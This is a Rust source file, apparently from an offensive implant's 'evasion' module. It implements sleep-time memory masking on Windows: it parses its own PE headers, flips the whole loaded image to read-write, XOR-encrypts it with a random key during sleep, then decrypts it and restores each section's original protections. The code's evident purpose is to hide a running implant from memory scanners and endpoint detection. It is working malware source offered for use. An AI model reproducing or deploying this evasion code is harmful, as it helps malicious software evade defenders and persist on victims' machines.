use windows_sys::Win32::System::Memory::{VirtualProtect, PAGE_READWRITE, PAGE_EXECUTE_READ, MEMORY_BASIC_INFORMATION, VirtualQuery};
use std::ptr::null_mut;
use rand::Rng;

/// PE Header structures for surgical restoration
#[repr(C)]
struct SectionHeader {
    name: [u8; 8],
    virtual_size: u32,
    virtual_address: u32,
    size_of_raw_data: u32,
    pointer_to_raw_data: u32,
    pointer_to_relocations: u32,
    pointer_to_linenumbers: u32,
    number_of_relocations: u16,
    number_of_linenumbers: u16,
    characteristics: u32,
}

unsafe fn get_pe_info() -> (usize, usize, Vec<(usize, usize, u32)>) {
    let mut mbi: MEMORY_BASIC_INFORMATION = std::mem::zeroed();
    if VirtualQuery(get_pe_info as *const _, &mut mbi, std::mem::size_of::<MEMORY_BASIC_INFORMATION>()) == 0 {
        return (0, 0, Vec::new());
    }
    
    let base = mbi.AllocationBase as *const u8;
    let dos_header = base as *const u16;
    if *dos_header != 0x5A4D { return (0, 0, Vec::new()); }
    
    let nt_off = *(base.add(0x3C) as *const u32) as usize;
    let nt_header = base.add(nt_off);
    
    // SizeOfImage in PE32+ Optional Header is at offset 0x50 (80)
    // Offset = 4 (Sig) + 20 (FileHdr) + 80 = 104
    let img_size = *(nt_header.add(104) as *const u32) as usize;
    
    // Parse Sections
    let n_sections = *(nt_header.add(6) as *const u16) as usize;
    let opt_hdr_size = *(nt_header.add(20) as *const u16) as usize;
    let section_headers = nt_header.add(24 + opt_hdr_size) as *const SectionHeader;
    
    let mut sections = Vec::new();
    for i in 0..n_sections {
        let sh = &*section_headers.add(i);
        let v_addr = sh.virtual_address as usize;
        let v_size = sh.virtual_size as usize;
        let chars = sh.characteristics;
        
        // Map PE characteristics to Win32 Protections
        use windows_sys::Win32::System::Memory::*;
        let prot = match (chars & 0x20000000 != 0, chars & 0x80000000 != 0) {
            (true, true)   => PAGE_EXECUTE_READWRITE,
            (true, false)  => PAGE_EXECUTE_READ,
            (false, true)  => PAGE_READWRITE,
            (false, false) => PAGE_READONLY,
        };
        
        if v_size > 0 {
            sections.push((base as usize + v_addr, v_size, prot));
        }
    }
    
    (base as usize, img_size, sections)
}

pub unsafe fn r_op_sleep(ms: u32) {
    if crate::evasion::loader::is_module_active() {
        std::thread::sleep(std::time::Duration::from_millis(ms as u64));
        return;
    }

    let (base_addr, size, sections) = get_pe_info();
    if base_addr == 0 || size == 0 {
        std::thread::sleep(std::time::Duration::from_millis(ms as u64));
        return;
    }

    let mut rng = rand::thread_rng();
    let key: u8 = rng.gen_range(1..255);

    crate::trace(&format!("[SLEEP] Masking memory (Base: 0x{:X}, Size: {} bytes, Key: 0x{:X})", base_addr, size, key));

    let mut old_prot = 0u32;
    // 1. Flip EVERYTHING to RW for encryption
    if VirtualProtect(base_addr as _, size, PAGE_READWRITE, &mut old_prot) != 0 {
        
        // 2. XOR Mask (Encrypt)
        let mem_slice = std::slice::from_raw_parts_mut(base_addr as *mut u8, size);
        for i in 0..size {
            mem_slice[i] ^= key;
        }

        // 3. Sleep
        std::thread::sleep(std::time::Duration::from_millis(ms as u64));

        // 4. Decrypt
        for i in 0..size {
            mem_slice[i] ^= key;
        }

        // 5. SURGICAL RESTORATION
        // Restore each section's original protection instead of forcing RX globally
        for (addr, s_size, prot) in sections {
            let mut tmp = 0u32;
            VirtualProtect(addr as _, s_size, prot, &mut tmp);
        }
        
        crate::trace("[SLEEP] Memory restored surgically (Sections handled).");
    } else {
        std::thread::sleep(std::time::Duration::from_millis(ms as u64));
    }
}
